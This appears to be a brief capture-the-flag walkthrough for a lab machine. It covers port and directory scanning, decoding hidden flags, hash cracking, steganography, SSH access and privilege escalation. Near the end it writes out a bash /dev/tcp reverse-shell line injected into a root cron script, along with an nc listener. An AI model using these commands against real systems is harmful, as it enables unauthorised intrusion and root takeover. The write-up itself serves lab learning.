**1. Nmap**

`nmap -A -T5 -p- 10.10.223.208`

**2. Gobuster 2x**
**Flag 1 On Last Directory (base64)**

`gobuster dir -w small.txt -u http://10.10.223.208/`



**3. Port 65524**
**Flag2**

/robots.txt

**Flag 3 is on the page look closer**

"Apache 2 It Works For Me"

**?**

`<p hidden>its encoded with ba....:Censored</p>`

**its base62**

**4.Hidden Dir**
On page there is a hash its encrypted with gost use online hash cracking website and you got the password

Get jpg file

Use steghide to extract text file

we got username and a password (encoded with binary)

**5.ssh**

login message is suspicious look for cronjobs


`cat /etc/crontab`

there is a file named mysecretjob.sh

`cd /var/www/`

move to directory

`echo "bash -i >& /dev/tcp/yourip/8080 0>&1" >> .mysecretcronjob.sh` 

`nc -lnvp 8080`

`and you got a root shell (root.txt is hidden use ls -al to see it)`

**Or** 

`cat /root/.root.txt > /home/boring/root.txt`

